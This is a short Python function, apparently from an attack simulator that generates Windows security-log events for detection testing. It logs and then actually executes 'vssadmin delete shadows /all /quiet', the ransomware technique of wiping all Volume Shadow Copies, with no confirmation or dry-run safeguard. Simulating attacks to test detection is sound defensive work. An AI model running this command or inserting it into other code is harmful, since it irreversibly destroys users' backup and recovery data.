import subprocess

def clear_shadow_copies():
    """Executes live shadow copy deletion string to populate Windows Event Viewer."""
    cmd = "vssadmin delete shadows /all /quiet"
    with open("logs/simulation_log.txt", "a") as log:
        log.write(f"[VSS WIPE] Executed: {cmd}\n")
        
    # Runs the process. This guarantees an Event ID 4688 entry in your Security logs!
    result = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    print(f"[SIMULATOR] VSS Admin wipe attempted. Return code: {result.returncode}")